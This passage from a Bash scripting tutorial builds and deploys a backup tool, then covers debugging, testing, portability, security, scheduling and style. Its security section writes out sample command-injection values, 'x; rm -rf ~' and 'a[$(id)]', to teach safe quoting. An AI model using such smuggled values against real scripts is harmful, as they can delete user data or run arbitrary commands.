Notice the order: the safety check happens *before* `mkdir`, so a refused run leaves no trace. Stripping a trailing `/` in `"${src_abs%/}"/*` ensures even backing up `/` itself is caught (`/*` instead of `//*`). And skipping `acquire_lock` during `--dry-run` ensures a dry run truly writes nothing to disk (not even `.snapkeep.lock`) and works against read-only destinations.

### 31. The Backup, the Rotation and `main`

#### Making the Backup Atomically
The single most important trick in this script: **never write directly to the final file name.** Write to a hidden temp file in the same directory, check it, then `mv` it into place. A rename within one filesystem is atomic, so anything that looks like `site-20261203-020000.tar.gz` is always a complete archive. If `tar` fails halfway, the `ERR` trap logs it, `set -e` stops the script, and `cleanup` deletes the partial temp file.

```bash
make_backup() {
  local stamp final size
  stamp=$(date '+%Y%m%d-%H%M%S')
  final="$DEST_DIR/$NAME-$stamp.tar.gz"
  [[ ! -e $final ]] || die "backup already exists: $final"

  if ((DRY_RUN)); then
    info "[dry-run] would write $final"
    return 0
  fi

  # Write to a hidden temp file first, then rename: a half-written
  # archive never looks like a real backup.
  TMP_FILE=$(mktemp "$DEST_DIR/.$NAME-$stamp.XXXXXX")
  info "backing up $SOURCE_DIR -> $final"
  tar -czf "$TMP_FILE" -C "$SOURCE_DIR" .
  tar -tzf "$TMP_FILE" >/dev/null   # can we read it back?
  mv -- "$TMP_FILE" "$final"
  TMP_FILE=""
  size=$(du -h -- "$final" | cut -f1)
  info "wrote $final ($size)"
}

rotate() {
  local d='[0-9]'
  local stamp_glob="$d$d$d$d$d$d$d$d-$d$d$d$d$d$d"
  # The glob is meant to expand here, and it sorts oldest first.
  # shellcheck disable=SC2206
  local backups=("$DEST_DIR/$NAME"-$stamp_glob.tar.gz)
  local count=${#backups[@]} i
  debug "found $count backup(s) of $NAME, keeping $KEEP"
  ((count > KEEP)) || return 0
  for ((i = 0; i < count - KEEP; i++)); do
    info "rotating out ${backups[i]##*/}"
    run rm -f -- "${backups[i]}"
  done
}
```

`tar -tzf` reading the whole archive back is a cheap sanity check that the gzip stream is complete. (It's not a full restore test; Section 32 covers that.) `mktemp` creates the file readable only by its owner, which is exactly right for backups that may contain secrets, and `mv` keeps those permissions.

#### Rotation Without Surprises
The timestamp format `YYYYmmdd-HHMMSS` was chosen so that sorting by *name* equals sorting by *time*, and Bash sorts glob results by name. So the oldest backups come first in the array, and deleting "all but the last `KEEP`" is a simple loop. The glob matches *only* our exact pattern, eight digits, a dash, six digits, so a file like `my-site-old.tar.gz` or another tool's `my-site-2024-archive.tar.gz` is never touched. Every deletion goes through `run`, so `--dry-run` shows what would be rotated out.

The `# shellcheck disable=SC2206` comment is a **directive** (Section 33). ShellCheck normally warns about an unquoted variable in an array assignment; here the glob expansion is deliberate, and the comment documents that for both the tool and the next reader.

#### `main`: The Whole Story on One Screen
```bash
main() {
  parse_args "$@"
  settle_settings
  trap cleanup EXIT
  trap 'on_error "$?" "$LINENO" "$BASH_COMMAND"' ERR
  trap 'warn "interrupted"; exit 130' INT
  trap 'warn "terminated"; exit 143' TERM

  if ((DRY_RUN)); then info "dry run: nothing will be changed"; fi
  prepare_dest
  make_backup
  rotate
  info "done"
}

main "$@"
```

Read `main` and you know what the program does. Traps are set after argument parsing, so `--help` and usage errors exit cleanly without them, and before any work, so every real failure is covered. The INT and TERM traps exit with the conventional 128+signal codes (130 and 143, Section 15), which in turn fires the `EXIT` cleanup.

#### Take It for a Spin
```bash
chmod +x snapkeep
mkdir -p "/tmp/demo/my site" && echo hi > "/tmp/demo/my site/index.html"
./snapkeep --dry-run --dest /tmp/demo/backups "/tmp/demo/my site"
./snapkeep --verbose --dest /tmp/demo/backups --keep 3 "/tmp/demo/my site"
for i in 1 2 3 4; do sleep 1; ./snapkeep -d /tmp/demo/backups -k 3 "/tmp/demo/my site"; done
ls /tmp/demo/backups          # exactly 3 backups left
./snapkeep --keep 0 "/tmp/demo/my site"; echo "exit: $?"   # validation error, exit 1
```
```text
2026-12-03T14:02:11-0500 [INFO] snapkeep: dry run: nothing will be changed
2026-12-03T14:02:11-0500 [INFO] snapkeep: [dry-run] would run: mkdir -p -- /tmp/demo/backups
2026-12-03T14:02:11-0500 [INFO] snapkeep: [dry-run] would write /tmp/demo/backups/my-site-20261203-140211.tar.gz
2026-12-03T14:02:11-0500 [INFO] snapkeep: done
```

### 32. Ship It: Tests, Install and a systemd Timer

#### Test It with bats-core
A tool that deletes files deserves tests. **bats-core** (Section 34 covers it in depth) runs `@test` blocks written in Bash. Each test gets a fresh temporary folder (`$BATS_TEST_TMPDIR`), and `run` captures a command's `$status` and `$output`. Save this as `test/snapkeep.bats` next to the script:

```bash
#!/usr/bin/env bats
# test/snapkeep.bats: run with `bats test/` from the project folder.

setup() {
  SNAPKEEP="$BATS_TEST_DIRNAME/../snapkeep"
  SRC="$BATS_TEST_TMPDIR/my site"
  DEST="$BATS_TEST_TMPDIR/backups"
  mkdir -p "$SRC/sub"
  echo "hello" > "$SRC/index.html"
  echo "data" > "$SRC/sub/file with spaces.txt"
}

count_backups() {
  find "$DEST" -name 'my-site-*.tar.gz' | wc -l | tr -d ' '
}

@test "--help prints usage and exits 0" {
  run "$SNAPKEEP" --help
  [ "$status" -eq 0 ]
  [[ $output == *"Usage: snapkeep"* ]]
}

@test "creates one readable backup named after the source" {
  run "$SNAPKEEP" --dest "$DEST" "$SRC"
  [ "$status" -eq 0 ]
  [ "$(count_backups)" -eq 1 ]
  tar -tzf "$DEST"/my-site-*.tar.gz | grep -q 'file with spaces.txt'
}

@test "keeps only the newest N backups" {
  mkdir -p "$DEST"
  for day in 01 02 03 04 05; do
    touch "$DEST/my-site-202601${day}-020000.tar.gz"
  done
  run "$SNAPKEEP" --dest "$DEST" --keep 3 "$SRC"
  [ "$status" -eq 0 ]
  [ "$(count_backups)" -eq 3 ]
  [ ! -e "$DEST/my-site-20260101-020000.tar.gz" ]
}

@test "--dry-run changes nothing" {
  run "$SNAPKEEP" --dry-run --dest "$DEST" "$SRC"
  [ "$status" -eq 0 ]
  [[ $output == *"would write"* ]]
  [ ! -e "$DEST" ]
}

@test "rejects a bad --keep value" {
  run "$SNAPKEEP" --keep zero --dest "$DEST" "$SRC"
  [ "$status" -eq 1 ]
  [[ $output == *"--keep must be"* ]]
}

@test "refuses a destination inside the source" {
  run "$SNAPKEEP" --dest "$SRC/backups" "$SRC"
  [ "$status" -eq 1 ]
  [ ! -e "$SRC/backups" ]
}
```

```bash
bats test/
```
```text
snapkeep.bats
 ✓ --help prints usage and exits 0
 ✓ creates one readable backup named after the source
 ✓ keeps only the newest N backups
 ✓ --dry-run changes nothing
 ✓ rejects a bad --keep value
 ✓ refuses a destination inside the source

6 tests, 0 failures
```

Notice the test source folder is `my site`, with a space, and one file is `file with spaces.txt`. Always test with the names that break scripts.

#### Lint It, Install It, Configure It
```bash
shellcheck snapkeep                                # Must be clean before it ships (Section 33)
sudo install -m 0755 snapkeep /usr/local/bin/snapkeep
sudo install -d -m 0750 /etc/snapkeep /var/backups/snapkeep
sudo tee /etc/snapkeep/www.conf > /dev/null <<'EOF'
# snapkeep settings for the website
DEST_DIR=/var/backups/snapkeep
KEEP=14
NAME=www
EOF
sudo snapkeep --config /etc/snapkeep/www.conf --dry-run /var/www   # Rehearse first
```

#### Schedule It with a systemd Timer
On systemd distros, a **timer** unit triggers a **service** unit on a schedule (Section 37 compares this with cron). Create two files.

`/etc/systemd/system/snapkeep-www.service`:
```ini
[Unit]
Description=snapkeep backup of /var/www

[Service]
Type=oneshot
ExecStart=/usr/local/bin/snapkeep --config /etc/snapkeep/www.conf /var/www
Nice=10
IOSchedulingClass=idle
```

`/etc/systemd/system/snapkeep-www.timer`:
```ini
[Unit]
Description=Nightly snapkeep backup of /var/www

[Timer]
OnCalendar=*-*-* 02:30:00
RandomizedDelaySec=15m
Persistent=true

[Install]
WantedBy=timers.target
```

`Type=oneshot` means "runs to completion, then exits." `Persistent=true` runs a missed backup at next boot if the machine was off at 2:30. `RandomizedDelaySec` spreads the start over 15 minutes so a fleet of servers doesn't hammer shared storage at the same second. `Nice` and `IOSchedulingClass=idle` keep the backup from slowing the website down.

```mermaid
flowchart LR
  T["snapkeep-www.timer (02:30 daily)"] --> S["snapkeep-www.service (oneshot)"]
  S --> B["/usr/local/bin/snapkeep"]
  B --> F["/var/backups/snapkeep/www-*.tar.gz"]
  B -- "stderr" --> J["journald: journalctl -u snapkeep-www"]
```

```bash
sudo systemctl daemon-reload
sudo systemctl enable --now snapkeep-www.timer     # Start the timer now and at every boot
systemctl list-timers snapkeep-www.timer           # When is the next run?
sudo systemctl start snapkeep-www.service          # Run it once right now, as the timer would
journalctl -u snapkeep-www.service -n 20           # Read its log lines
systemd-analyze calendar '*-*-* 02:30:00'          # Check an OnCalendar expression
```

#### Finally: Restore Once
A backup you've never restored is just a hope. Do it once now, and again every few months:

```bash
mkdir -p /tmp/restore-test
tar -xzf "$(ls /var/backups/snapkeep/www-*.tar.gz | tail -n 1)" -C /tmp/restore-test
diff -r /var/www /tmp/restore-test && echo "restore matches"
```

> [!NOTE]
> **Where to go from here.** Real setups also copy backups *off* the machine (`rsync` or `rclone` to another host or object storage), alert on failure (a systemd `OnFailure=` unit, or a ping to a monitoring service at the end of each run), and may need GNU tar's exit code 1 ("file changed as we read it") treated as a warning for busy folders. Each is a small, well-contained addition to the structure you now have.

> **Try It Yourself (10 mins):** Build `snapkeep` from the pieces, run the "spin" commands above, then break it on purpose: start one copy with a big source folder and immediately start a second (on Linux you'll see the lock error); press Ctrl+C mid-backup and confirm no hidden `.my-site-…` temp file is left in the destination (`ls -a`).
---

## Part 5: Shipping Like a Pro

`snapkeep` works. This last part is about the habits that keep *every* script working: finding bugs, testing, running on other machines, staying secure, scheduling, style, and what to do when something breaks anyway.

### 33. Debugging: `bash -x`, `PS4` and ShellCheck (Non-Negotiable)

#### Trace Mode: Watch Every Command Run
`-x` (xtrace) prints each command *after* expansion, prefixed with `+`, before running it. It shows you what Bash actually did, not what you thought you wrote:

```bash
bash -x ./deploy.sh staging        # Trace the whole script
set -x; risky_part; set +x         # Trace one region
bash -n ./deploy.sh                # Syntax check only: parse, don't run
```

The default `+` prefix tells you little. Set `PS4` to include the file, line and function, and traces become a map:

```bash
export PS4='+ ${BASH_SOURCE##*/}:${LINENO}:${FUNCNAME[0]:-main}: '
bash -x ./snapkeep --dry-run /tmp/demo
# + snapkeep:241:main: trap cleanup EXIT
# + snapkeep:247:main: prepare_dest
```

(Bash 4.1+ can send the trace to its own file with `exec 5> trace.log; BASH_XTRACEFD=5`, keeping it out of your normal output.) Remember that `-x` prints secrets too; never trace around tokens (Section 36).

#### ShellCheck: The Linter You Always Run
**ShellCheck** is a static analyzer for shell scripts. It reads your script without running it and flags the bugs this whole guide warns about: unquoted variables, `cd` without `|| exit`, `local x=$(cmd)`, a `[[` in a `#!/bin/sh` script, unused variables, and hundreds more. Every warning has a code with a wiki page explaining it (`SC2086`, `SC2164` …).

```bash
sudo apt install shellcheck      # or: brew install shellcheck / dnf install ShellCheck
shellcheck deploy.sh             # Lint one file
shellcheck -x scripts/*.sh       # -x: follow files you `source`
shellcheck -S warning *.sh       # Only warnings and errors, not style notes
```

```text
In deploy.sh line 7:
rm -rf $BUILD_DIR/*
       ^--------^ SC2086 (info): Double quote to prevent globbing and word splitting.
```

When a warning is wrong for a specific line (it happens), disable it *for that line*, with a reason, as `snapkeep` does:

```bash
# Deliberate: TOKEN_ARGS is empty or a complete flag list.
# shellcheck disable=SC2086
curl $TOKEN_ARGS https://example.com
```

**The Pro Enough Rule:** ShellCheck is not optional. Run it in your editor (VS Code, Neovim and most others have integrations) and in CI, so no script merges with warnings. It's the single biggest quality upgrade for the least effort in this guide. Pair it with **shfmt** (a formatter) so nobody argues about indentation again.

> **Try It Yourself (3 mins):** Paste this into a file and run ShellCheck on it (or use shellcheck.net). Fix every warning.
> ```bash
> #!/bin/bash
> for f in $(ls *.txt); do
>   cd $dir
>   cat $f | grep -c foo
> done
> ```

---

### 34. Testing Scripts with bats-core

Scripts get tested less than any other code, and they delete more files than any other code. **bats-core** (Bash Automated Testing System) makes testing them almost painless: each test is a Bash function, and a failing command fails the test.

```bash
brew install bats-core       # macOS;  Debian/Ubuntu: sudo apt install bats;  or: npm install -g bats
bats test/                   # Run every .bats file in test/
bats --tap test/             # TAP output for CI systems
```

The essentials, most of which you saw in Section 32:

| Piece | What it does |
| :--- | :--- |
| `@test "name" { … }` | One test; fails if any command in it fails |
| `run cmd args` | Runs `cmd`, captures `$status`, `$output` and `$lines` without failing the test |
| `setup` / `teardown` | Run before / after every test |
| `setup_file` / `teardown_file` | Run once per file |
| `$BATS_TEST_TMPDIR` | A fresh temp directory per test, removed afterward |
| `$BATS_TEST_DIRNAME` | The folder the `.bats` file is in (find your script from it) |
| `skip "reason"` | Skip a test (e.g., `command -v flock \|\| skip "no flock"`) |

The companion libraries **bats-support** and **bats-assert** add readable assertions like `assert_success`, `assert_output --partial "Usage"` and `assert_line`, with much better failure messages than a bare `[ "$status" -eq 0 ]`.

#### What to Test
- **The happy path** with names containing spaces.
- **Every validation error**: bad flags, bad values, missing files. Check the exit code and the message.
- **Destructive behavior**: what's deleted and, more importantly, what *isn't*.
- **Dry-run** truly changes nothing.

#### Make Scripts Testable
Put logic in functions and guard `main` so tests can `source` the file and call functions directly:

```bash
if [[ ${BASH_SOURCE[0]} == "$0" ]]; then   # Only when executed, not when sourced
  main "$@"
fi
```

Run your tests and ShellCheck in CI on every push (*the Pro Enough Guide to Git & GitHub* and *the Pro Enough Guide to DevSecOps* cover pipelines).

> **Try It Yourself (5 mins):** Write `test/hello.bats` for Section 4's `hello.sh`: one test that it greets "world" by default, and one that `./hello.sh "Sam Posten"` prints the full name. Run `bats test/`.

---

### 35. Portability: POSIX `sh`, GNU vs. BSD, and Bash 3.2

"Works on my machine" usually means "works with *my* shell and *my* version of `sed`." Decide early where your script must run.

#### Choose Your Target
- **Linux servers and CI only:** write Bash 4+ freely. This is most scripts.
- **Must also run on stock macOS:** stay Bash 3.2-compatible *or* tell users to `brew install bash` and use `#!/usr/bin/env bash`.
- **Tiny containers (Alpine, BusyBox) or `/bin/sh` contexts:** write POSIX `sh` and test with `dash`.

#### Bash-Only Features to Avoid in POSIX `sh`

| Bash | POSIX `sh` alternative |
| :--- | :--- |
| `[[ … ]]` | `[ … ]` with every variable quoted |
| Arrays | `"$@"` (`set -- a b c` rebuilds it) or newline-separated strings |
| `$(( ))` | Works in POSIX too; `(( ))` as a command doesn't |
| `<( )` process substitution | Temp files from `mktemp` |
| `local` | Not in POSIX (dash supports it anyway) |
| `function f {` | `f() {` |
| `echo -e` | `printf` (always prefer `printf` for anything but plain text) |
| `source file` | `. file` |
| `set -o pipefail` | Added to POSIX in its 2024 edition; check your target shell |

`checkbashisms` (from Debian's devscripts) and `shellcheck --shell=sh` catch most of these.

#### Bash 3.2 Gotchas (Stock macOS)
Missing in 3.2: associative arrays, `mapfile`/`readarray`, `${var,,}` and `${var^^}`, `**` globstar, `&>>`, `|&`, `wait -n`, namerefs (`local -n`), `printf '%(…)T'`, `$EPOCHSECONDS`, and `[[ -v ]]`. Also, an empty array under `set -u` is an error before 4.4 (Section 10). If you write for 3.2, test with `/bin/bash` on a Mac.

#### GNU vs. BSD Tools
Linux ships GNU coreutils; macOS ships BSD-flavored versions with different flags:

| Job | Linux (GNU) | macOS (BSD) |
| :--- | :--- | :--- |
| Edit file in place | `sed -i 's/a/b/' f` | `sed -i '' 's/a/b/' f` |
| Date 3 days ago | `date -d '3 days ago' +%F` | `date -v -3d +%F` |
| File size in bytes | `stat -c %s f` | `stat -f %z f` |
| Number of CPUs | `nproc` | `sysctl -n hw.ncpu` |
| Perl regex in grep | `grep -P` | Not available; use `grep -E` |
| Lock a file | `flock` | Not installed by default |
| Run with a time limit | `timeout 10 cmd` | Not installed by default |

Ways out: stick to POSIX flags; branch on `uname -s` (Section 12); write to a temp file and `mv` instead of `sed -i`; or install GNU tools on macOS with `brew install coreutils gnu-sed`, which adds them with a `g` prefix (`gdate`, `gsed`, `gtimeout`).

> **Try It Yourself (3 mins):** On any Linux box with `dash`, save `[[ 1 == 1 ]] && echo ok; arr=(a b); echo "${arr[1]}"` as `t.sh`, then run `bash t.sh` and `dash t.sh`. Rewrite it so both print the same thing.

---

### 36. Security: Injection, `eval`, Hostile Filenames, Secrets and Temp Races

Scripts often run as root, from cron, on data they didn't create. That makes small mistakes into security holes. Practice the attacks below only on your own machine or a throwaway VM.

#### Command Injection
The bug: text from outside (a filename, a form field, a webhook payload, a git branch name) gets treated as *code*. It happens whenever you build a command string and hand it to a shell:

```bash
# DANGEROUS: if $file is  x; rm -rf ~  this runs the rm
bash -c "wc -l $file"
ssh web1 "cat /srv/uploads/$file"        # The remote shell parses $file too!

# SAFE: pass data as arguments, never as code
bash -c 'wc -l -- "$1"' _ "$file"
ssh web1 "cat -- $(printf '%q' "/srv/uploads/$file")"   # Quote for the remote shell
```

The same rule applies to `awk` (`-v`), `jq` (`--arg`), `find -exec` (`{}`), SQL (`psql -v`), and anything else with its own language: **data goes in as arguments or variables, never pasted into program text.** Watch out for **Bash arithmetic injection** too: `$(( x + 1 ))`, `(( x > 0 ))`, `[[ $x -eq 0 ]]`, and `declare -i n=$x` all evaluate `$x` as an expression, so an untrusted value like `a[$(id)]` runs `id`. Validate numeric input against a regex *before* any arithmetic.

#### `eval` Is Almost Always Wrong
`eval` runs a string as Bash code. Any outside data in that string is an injection. Nearly every use has a safer replacement: arrays for building commands (Section 10), `printf -v "$name"` for dynamic assignment (Section 26), `${!name}` or namerefs for indirection (Section 9). If you think you need `eval`, you probably need an array.

#### Hostile Filenames
- **Leading dashes:** a file named `-rf` becomes an option. Use `--` (`rm -- "$f"`) and `./*` globs.
- **Spaces and newlines:** quote every expansion; pass lists with NUL (`-print0`, Section 24).
- **Empty variables in paths:** `rm -rf "$dir/"*` with an empty `dir` is `rm -rf /*`. Use `"${dir:?}"`.

#### Secrets
- **Never put secrets in command-line arguments.** Any user on the machine can see every process's arguments with `ps`. `mysql -pSuperSecret` is visible to everyone.
- **Environment variables are better, not perfect.** They're hidden from other users but visible to the same user and to root, and they're inherited by every child process. Unset them when done.
- **Files with tight permissions are often best:** `chmod 600 ~/.config/app/token`, then `token="$(<"$token_file")"`, or have the tool read the file itself (`curl -H @headerfile`, `--password-file`).
- **Turn off tracing** around secrets (`set +x`) and never log them.
- **Never commit them.** Use `.env.example` with fake values, and a scanner like gitleaks in CI.

#### Temp File Races
Predictable names in shared `/tmp` (`/tmp/backup.$$`) let another user create that path first, as a symlink to a file *you* can write, and your script then overwrites it. `mktemp` (Section 20) creates a new, randomly named file with safe permissions, atomically. Use it every time, and set `umask 077` at the top of scripts that create sensitive files.

#### Scripts Run as Root
Set a known `PATH` at the top (`PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`) so a writable directory early in someone's `PATH` can't hijack `tar`. Make sure root-run scripts and their config files are owned by root and not writable by anyone else. And never `curl … | sudo bash` a script you haven't read. *(The Pro Enough Guide to DevSecOps and the Pro Enough Cybersecurity Primer go deeper.)*

> [!WARNING]
> **Read before you run.** A script you didn't write, run with `sudo`, can do anything to your machine. Download it, read it (or at least run ShellCheck on it), *then* decide.

> **Try It Yourself (3 mins):** In a throwaway folder: `f='x; echo INJECTED'`. Run `bash -c "echo $f"` and `bash -c 'echo "$1"' _ "$f"`. Only the first prints `INJECTED` as a separate command.

---

### 37. Scheduling: cron, systemd Timers and launchd

The Linux guide's Section 23 introduced `cron`; Section 32 built a systemd timer. Here's how to choose, and the gotchas that make scheduled scripts fail.

| | cron | systemd timer | launchd |
| :--- | :--- | :--- | :--- |
| Where | Every Unix | Most Linux distros | macOS |
| Define | One line in `crontab -e` | `.service` + `.timer` files | A `.plist` file |
| Logs | Only what you redirect | `journalctl -u name` automatically | `StandardOutPath` in the plist |
| Missed runs (off / asleep) | Skipped | `Persistent=true` catches up (even after power-off) | Runs at next wake from sleep (skipped if powered off) |
| Prevent overlap | You add `flock` | A service can't start twice | One job at a time |
| Test now | Wait, or copy the line | `systemctl start name.service` | `launchctl kickstart` |

#### cron, Done Right
```cron
SHELL=/bin/bash
PATH=/usr/local/bin:/usr/bin:/bin
MAILTO=""
30 2 * * * /usr/bin/flock -n /home/sam/logs/report.lock /home/sam/bin/report.sh >> /home/sam/logs/report.log 2>&1
0 3 * * 1 /home/sam/bin/weekly.sh "$(date +\%F)" >> /home/sam/logs/weekly.log 2>&1
```

Four cron facts that cause most "works in my terminal, not in cron" reports (Section 39):
1. **Tiny environment.** cron's `PATH` is usually just `/usr/bin:/bin`, `HOME` may differ, and your `~/.bashrc` is never read. Set `PATH` at the top of the crontab or the script.
2. **`/bin/sh` by default.** Commands on the crontab line run in `sh`, not Bash, unless you set `SHELL`.
3. **`%` is special.** In a crontab line, `%` means newline. Escape it as `\%` (see `date +\%F` above), or move the logic into the script.
4. **Output vanishes.** Unless redirected, output goes to local mail nobody reads. Always append to a log.

#### launchd on macOS
macOS still has cron, but Apple's native scheduler is **launchd**. A user job is a property-list file in `~/Library/LaunchAgents/` with a `Label`, a `ProgramArguments` array, and a `StartCalendarInterval` (for example, `Hour` 2, `Minute` 30). Load it with `launchctl bootstrap gui/$(id -u) ~/Library/LaunchAgents/com.example.backup.plist`. It's more verbose than a crontab line, but it runs jobs missed while the Mac was asleep.

> **Try It Yourself (3 mins):** Add `* * * * * env > /tmp/cron-env.txt` with `crontab -e`, wait a minute, then compare with your shell: `diff <(sort /tmp/cron-env.txt) <(env | sort)`. Remove the line afterward.

---

### 38. Style: Writing Scripts Other People Can Read

Your script will be read far more often than it's written, usually by someone tired, at night, trying to work out why it deleted something. Google publishes a widely followed Shell Style Guide; these are its main ideas, plus a few of ours, in our own words:

1. **Know when to stop.** If a script outgrows a hundred or two lines or needs real data structures, rewrite it in a general-purpose language (Section 1).
2. **Start every file the same way:** `#!/usr/bin/env bash`, a comment that says what it does and how to call it, then `set -euo pipefail`.
3. **Functions for everything, `main` at the bottom,** called as `main "$@"` on the last line. Keep functions short and give them `lower_snake_case` names that say what they do.
4. **`local` every function variable.** `UPPER_CASE` only for constants and exported variables, and mark constants `readonly`.
5. **Quote every expansion; use `"$@"` and arrays,** never strings, to hold lists or commands.
6. **`[[ ]]` for tests, `(( ))` for math, `$(…)` for substitution.** No backticks, no `expr`, no `let`.
7. **Errors go to stderr, with context, and exit non-zero.** A `die` helper makes this easy.
8. **Two-space indents, lines under about 80 characters, `then` and `do` on the same line** as `if` and `for`. Let `shfmt -i 2 -ci -w` enforce it.
9. **Comment the *why*, not the *what*.** `# glob sorts oldest first` helps; `# loop over files` doesn't.
10. **ShellCheck-clean, always,** with any disabled check justified in a comment next to it.
11. **Drop the `.sh` extension for commands on `PATH`** (`snapkeep`, not `snapkeep.sh`); keep it for libraries that are only `source`d.

The test of good style: a teammate can read your script top to bottom once and say what it does, what it needs, and what happens when it fails.

> **Try It Yourself (5 mins):** Take the oldest script you've written (or the one from Section 33's exercise) and apply the list above. Run `shfmt -d` on it first to see how many formatting changes it would make.

---

### 39. The "Something Broke, Now What?" Playbook

When a script misbehaves, don't start changing random lines. Get information first.

```mermaid
flowchart TD
  A["Script misbehaves"] --> B{"Error message?"}
  B -- "yes" --> C["Read it; the last lines are specific"]
  B -- "no, silent exit" --> D["Run bash -x and check echo $?"]
  C --> E{"Only fails under cron or systemd?"}
  D --> E
  E -- "yes" --> F["Compare environments: PATH, HOME, shell, cwd"]
  E -- "no" --> G["Run ShellCheck; look for quoting bugs"]
  F --> H["Fix, then reproduce the exact failing run"]
  G --> H
```

**The five-step loop:** (1) read the *actual* error and the exit code (`echo $?`); (2) reproduce it with `bash -x` and a good `PS4` (Section 33); (3) run ShellCheck; (4) check the environment and inputs: which user, which directory, which `PATH`, which file; (5) make the smallest fix, then add a test (Section 34) so it can't come back.

#### "It works in my terminal but not in cron"
Almost always the environment (Section 37). The script calls `node` or `aws` from `/usr/local/bin`, which isn't on cron's `PATH`; it uses a relative path but cron starts in `$HOME`; or the crontab line has an unescaped `%`. Fixes: set `PATH` explicitly, `cd "$(dirname "$0")"` or use absolute paths, escape `%`, and redirect output to a log so you can see the error. To test, simulate cron's environment: `env -i HOME="$HOME" PATH=/usr/bin:/bin /bin/sh -c '/path/to/script.sh'`.

#### "It breaks on files with spaces"
An unquoted expansion somewhere (Section 7). Run ShellCheck and fix every SC2086. Check for `for f in $(ls)` or `$(find …)` loops (Section 24), `xargs` without `-0`, and commands built in strings instead of arrays.

#### "`line 12: name: unbound variable`"
`set -u` caught a variable that was never set: a typo, a missing argument (`$1` when no argument was given), or an optional environment variable. Fix the typo, check `$#` before using positional arguments, or give a default: `${1:-}`, `${DEBUG:-0}`. On Bash 3.2 and 4.0–4.3, an empty array triggers this too (Section 10).

#### "`$'\r': command not found`" or "`bad interpreter: /usr/bin/env: 'bash\r'`"
The file has Windows **CRLF** line endings, so every line ends with an invisible carriage return (`^M`). It happens when a script is edited on Windows or checked out by Git with `autocrlf`. Confirm with `file script.sh` ("with CRLF line terminators") or `cat -A script.sh | head` (lines end in `^M$`). Fix with `dos2unix script.sh` or `sed -i 's/\r$//' script.sh`, then prevent it by adding `*.sh text eol=lf` to `.gitattributes` and setting your editor to LF.

#### "The script exits silently under `set -e`"
Some command returned non-zero and `-e` stopped the script without a word. Usual suspects: `grep` finding nothing, `((count++))` when count is 0, a `[[ … ]] && …` as the last line of a function, or `diff` finding differences (Section 5). Find it with `bash -x` (the last traced line is the culprit) or an `ERR` trap that prints `$LINENO` and `$BASH_COMMAND` (Section 20). Then decide: was it a real error (fix the cause) or an expected non-zero (add `|| true` or test it with `if`)?

#### Quick Reference

| Symptom | First thing to try | Section |
| :--- | :--- | :--- |
| `Permission denied` running `./script` | `chmod +x script`; check the shebang | 4 |
| `command not found` (exit 127) | Typo, or not on `PATH` (cron!) | 4, 37 |
| `[[: not found` | Running under `sh`; fix the shebang or call `bash` | 2, 35 |
| `syntax error near unexpected token` | `bash -n script`; check CRLF | 33, 39 |
| `unary operator expected` | Unquoted empty variable in `[ ]`; use `[[ ]]` | 11 |
| Variable empty after a `while` loop | Pipe into the loop ran a subshell; use `< <(…)` | 17 |
| `value too great for base` | Leading zero; use `10#$n` | 8 |
| Exit code 141 | SIGPIPE under `pipefail`, e.g. `\| head` | 5 |
| Loop over a file stops after one line | A command inside read stdin; use `read -u 3` | 13 |
| `here-document delimited by end-of-file` | Closing marker indented or has trailing spaces | 16 |

> [!CAUTION]
> **Never "fix" a failing script by removing `set -euo pipefail` or appending `|| true` everywhere.** That doesn't fix the bug; it hides it until it does real damage. Find the line, understand why it failed, and handle that case on purpose.

---

## Appendix A: The "Pro Enough" Bash Scripting Cheat Sheet

Grouped by job. The section number tells you where the full story lives.

### Script Skeleton & Running
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| Shebang | `#!/usr/bin/env bash` | Finds Bash on `PATH` (4) |
| Strict mode | `set -Eeuo pipefail` | Seatbelt, with holes (5) |
| Make runnable | `chmod +x script` | Then `./script` (4) |
| Syntax check / trace | `bash -n script` / `bash -x script` | Set `PS4` for line numbers (33) |
| Lint | `shellcheck script` | Non-negotiable (33) |
| Entry point | `main() { …; }` then `main "$@"` | Last line of the file (14) |

### Variables & Expansions
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| Assign / use | `x="value"` / `"$x"` | No spaces around `=`; always quote (6, 7) |
| Command output | `out="$(cmd)"` | Check with `if ! out="$(cmd)"` (8) |
| Integer math | `$(( a * 2 ))`, `(( a > b ))` | No floats; `10#$n` for leading zeros (8) |
| Default / required | `${x:-def}` / `${x:?msg}` | (9) |
| Basename / dirname | `${p##*/}` / `${p%/*}` | (9) |
| Strip extension | `${f%.*}` | `${f##*.}` gets it (9) |
| Replace all | `${s//old/new}` | (9) |
| Lower / upper case | `${s,,}` / `${s^^}` | Bash 4+ (9) |
| Length / substring | `${#s}` / `${s:2:3}` | (9) |

### Arrays
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| Create / append | `a=(x "y z")` / `a+=(w)` | (10) |
| All elements | `"${a[@]}"` | Always quoted (10) |
| Count / indexes | `${#a[@]}` / `${!a[@]}` | (10) |
| Lines into array | `mapfile -t a < file` | Bash 4+ (10) |
| Dictionary | `declare -A m=([k]=v)`; `"${m[k]}"` | Bash 4+ (10) |
| Command as array | `cmd=(rsync -a); "${cmd[@]}"` | Never a string (10) |

### Tests & Control Flow
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| String / pattern / regex | `[[ $a == b ]]`, `[[ $f == *.gz ]]`, `[[ $v =~ $re ]]` | `BASH_REMATCH` (11) |
| File tests | `-e -f -d -r -w -x -s -L` | (11) |
| Numbers | `(( n >= 3 ))` | (11) |
| Is a tool installed? | `command -v jq >/dev/null` | (12) |
| Multi-way branch | `case $x in a\|b) … ;; *) … ;; esac` | (12) |
| Read lines safely | `while IFS= read -r l \|\| [[ -n $l ]]; do …; done < f` | (13) |
| Counted loop | `for (( i=0; i<n; i++ ))` | (13) |
| Retry | `until cmd; do sleep 2; done` | (13) |
| On failure | `cmd \|\| die "msg"` | (15) |

### I/O, Pipes & Processes
| Task | Syntax | Notes |
| :--- | :--- | :--- |
| Both streams to file | `cmd > log 2>&1` | Order matters (16) |
| Message to stderr | `echo "msg" >&2` | (16) |
| Log everything from here | `exec >> log 2>&1` | (16) |
| Here-doc, no expansion | `cat <<'EOF'` … `EOF` | (16) |
| Here-string | `cmd <<< "$s"` | (16) |
| Every pipeline status | `"${PIPESTATUS[@]}"` | Read immediately (17) |
| Command as a file | `diff <(cmd1) <(cmd2)` | (17) |
| Loop keeps variables | `while …; done < <(cmd)` | (17) |
